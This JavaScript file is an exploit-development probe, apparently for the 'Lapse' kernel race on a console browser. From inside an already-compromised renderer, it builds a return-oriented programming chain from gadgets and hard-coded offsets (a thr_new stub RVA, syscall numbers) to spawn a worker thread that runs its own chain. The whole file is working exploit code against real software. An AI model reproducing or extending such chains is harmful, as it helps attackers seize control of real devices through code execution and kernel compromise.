// probe184 — worker thread running a ROP chain (Lapse race foundation).
//
// Lapse's race needs a second thread that executes syscalls while the main
// thread does its own (the worker calls aio_multi_delete).  probe26 proved
// thr_new works; probe27 proved the start_func=pop_rax pattern returns into a
// chain at the top of the thread stack.
//
// This probe builds that worker on the multi-pass harness:
//   worker chain: getpid -> store to `marker` -> thr_exit(0)
//   main chain:   thr_new(param, 0x68) -> nanosleep(50ms)
//
// Expected:
//   POC_OUT tag=marker = <pid>          (worker ran its chain)
//   POC_OUT tag=ctid / ptid = nonzero   (thr_new created the thread)
//   P184 worker pid=<n> ...
const p184_SYS_GETPID = 0x14;
const p184_SYS_THR_EXIT = 0x1af;
const p184_THR_NEW_STUB = 0x1d470; // libkernel_web thr_new stub RVA
const p184_ROUNDS = 1;

globalThis.POC_ROUNDS = p184_ROUNDS;

let p184_marker = 0;
let p184_ctid = 0;
let p184_ptid = 0;
let p184_param = 0;
let p184_tstack = 0;
let p184_tls = 0;
let p184_ts = 0;

function p184_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p184_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function poc_prepare() {
  const T = native_context.targets;
  const base = Number(T.errno_fn) - OFFSETS.lk_errno;

  p184_marker = malloc(8);
  p184_ctid = malloc(8);
  p184_ptid = malloc(8);
  p184_param = malloc(0x68);
  p184_tstack = malloc(0x800);
  p184_tls = malloc(0x40);
  p184_ts = malloc(0x10);
  write64(p184_marker, 0);
  write64(p184_ctid, 0);
  write64(p184_ptid, 0);
  write64(p184_ts, 0);
  write64(p184_ts + 8, 50000000);

  // Worker chain at the top of its own stack.
  const H = p184_tstack + 0x400;
  let o = H;
  const q = (v) => {
    write64(o, v);
    o += 8;
  };
  const pair = (g, v) => {
    q(g);
    q(v);
  };
  pair(T.pop_rax, p184_SYS_GETPID);
  q(T.syscall_wrapper);
  pair(T.pop_rdi, p184_marker);
  q(T.store_rax);
  pair(T.pop_rax, p184_SYS_THR_EXIT);
  pair(T.pop_rdi, 0);
  q(T.syscall_wrapper);

  for (let i = 0; i < 0x68; i++) write8(p184_param + i, 0);
  write64(p184_param + 0x00, T.pop_rax); // consumes the stack sentinel
  write64(p184_param + 0x08, 0);
  write64(p184_param + 0x10, p184_tstack);
  write64(p184_param + 0x18, 0x400);
  write64(p184_param + 0x20, p184_tls);
  write64(p184_param + 0x28, 0);
  write64(p184_param + 0x30, p184_ctid);
  write64(p184_param + 0x38, p184_ptid);
  write32(p184_param + 0x40, 0);
  write64(p184_param + 0x48, 0);

  globalThis.PROBE_OUTPUTS = [
    { addr: p184_marker, length: 8, tag: 'marker' },
    { addr: p184_ctid, length: 8, tag: 'ctid' },
    { addr: p184_ptid, length: 8, tag: 'ptid' },
  ];
}

function poc_run() {
  const T = native_context.targets;
  const base = Number(T.errno_fn) - OFFSETS.lk_errno;
  return [
    { address: base + p184_THR_NEW_STUB, args: [p184_param, 0x68], tag: 'thr_new_worker' },
    { rax: SYSCALL.nanosleep, address: T.syscall_wrapper, args: [p184_ts, 0], tag: 'nanosleep' },
  ];
}

function poc_done() {
  return true;
}

function poc_finish() {
  beacon(
    'P184',
    `marker=0x${p184_u64(p184_marker).toString(16)}|ctid=0x${p184_u64(p184_ctid).toString(16)}|ptid=0x${p184_u64(p184_ptid).toString(16)}`,
  );
}
